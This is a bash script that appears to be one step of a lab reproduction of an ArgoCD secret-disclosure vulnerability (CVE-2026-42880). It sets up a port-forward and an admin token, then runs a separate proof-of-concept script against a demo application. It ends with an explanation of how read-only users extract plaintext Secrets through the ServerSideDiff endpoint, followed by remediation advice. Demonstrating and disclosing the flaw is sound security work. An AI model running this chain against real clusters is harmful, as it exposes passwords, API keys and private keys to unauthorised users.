#!/usr/bin/env bash
# Step 06 — Port-forward ArgoCD API and run the extraction PoC
# =============================================================
# This is the exploitation step.  A user with only READ access to the
# demo-app ArgoCD Application can extract all plaintext Secret values.

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
POC_SCRIPT="$SCRIPT_DIR/../../poc/poc.py"
CREDS_FILE="$SCRIPT_DIR/../../creds.env"

# Resolve the Python binary — Windows ships 'python', Linux/macOS ship 'python3'
PYTHON=""
for candidate in python3 python py; do
    if command -v "$candidate" &>/dev/null; then
        # Reject the Windows Store stub (it exits non-zero with no args)
        if "$candidate" --version &>/dev/null 2>&1; then
            PYTHON="$candidate"
            break
        fi
    fi
done
if [[ -z "$PYTHON" ]]; then
    echo "ERROR: No Python interpreter found.  Install Python 3 and retry." >&2
    exit 1
fi
echo "[06] Using Python: $PYTHON ($($PYTHON --version 2>&1))"

# -----------------------------------------------------------------------
# Load credentials
# -----------------------------------------------------------------------
if [[ ! -f "$CREDS_FILE" ]]; then
    echo "ERROR: creds.env not found.  Run step 02 and step 04 first." >&2
    exit 1
fi
# shellcheck disable=SC1090
source "$CREDS_FILE"

# -----------------------------------------------------------------------
# Generate a token if one was not saved by step 04
# -----------------------------------------------------------------------
if [[ -z "${ARGOCD_TOKEN:-}" ]]; then
    echo -e "\033[33m[06] No saved token — generating one via ArgoCD login ...\033[0m"

    # Port-forward to 443 — ArgoCD port 80 only issues 307 redirects to HTTPS
    kubectl port-forward svc/argocd-server -n argocd 8080:443 &
    PF_PID=$!
    sleep 4

    argocd login localhost:8080 \
        --username admin \
        --password "$ARGOCD_PASSWORD" \
        --insecure > /dev/null

    ARGOCD_TOKEN=$(argocd account generate-token --account admin 2>/dev/null || true)

    if [[ -z "$ARGOCD_TOKEN" ]]; then
        echo "ERROR: Could not auto-generate token." >&2
        echo "  Run manually:  argocd account generate-token --account admin" >&2
        kill "$PF_PID" 2>/dev/null || true
        exit 1
    fi

    echo "ARGOCD_TOKEN=$ARGOCD_TOKEN" >> "$CREDS_FILE"
    kill "$PF_PID" 2>/dev/null || true
    sleep 1
fi

# -----------------------------------------------------------------------
# Start port-forward for PoC
# -----------------------------------------------------------------------
# ArgoCD port 80 always redirects to HTTPS — target port 443 directly.
echo -e "\n[06] Starting port-forward  localhost:8080 -> argocd-server:443 ..."
kubectl port-forward svc/argocd-server -n argocd 8080:443 &
PF_PID=$!
trap 'kill $PF_PID 2>/dev/null || true' EXIT
sleep 4

echo -e "\n\033[31m[06] Running CVE-2026-42880 PoC ...\033[0m"
echo "     Target  : localhost:8080 (HTTPS)"
echo "     App     : demo-app"
echo "     Project : default"
echo ""

# --tls tells the PoC to use HTTPS; cert verification is disabled for self-signed certs
"$PYTHON" "$POC_SCRIPT" localhost:8080 "$ARGOCD_TOKEN" demo-app default --tls

echo ""
echo -e "\033[36m[06] PoC complete.\033[0m"

cat <<'EXPLANATION'

============================================================
 WHAT JUST HAPPENED
============================================================
 1. The PoC called GET /api/v1/applications/demo-app/managed-resources
    to enumerate the Secrets managed by demo-app.

 2. For each Secret it called the ServerSideDiff gRPC endpoint:
    POST /application.ApplicationService/ServerSideDiff

 3. Because the Application carries:
      argocd.argoproj.io/compare-options: IncludeMutationWebhook=true
    ...the removeWebhookMutation() defence was skipped entirely.

 4. The SSA dry-run response from the Kubernetes API server contained
    the REAL Secret values (kept alive by 'external-manager').

 5. Those values flowed into the API response with NO masking,
    leaking database passwords, API keys, TLS private keys, etc.

============================================================
 REMEDIATION
============================================================
 Upgrade ArgoCD to v3.3.9 / v3.2.11 (or later).
 As a short-term workaround, remove the IncludeMutationWebhook=true
 annotation from all Applications if it is not strictly required.
============================================================
EXPLANATION
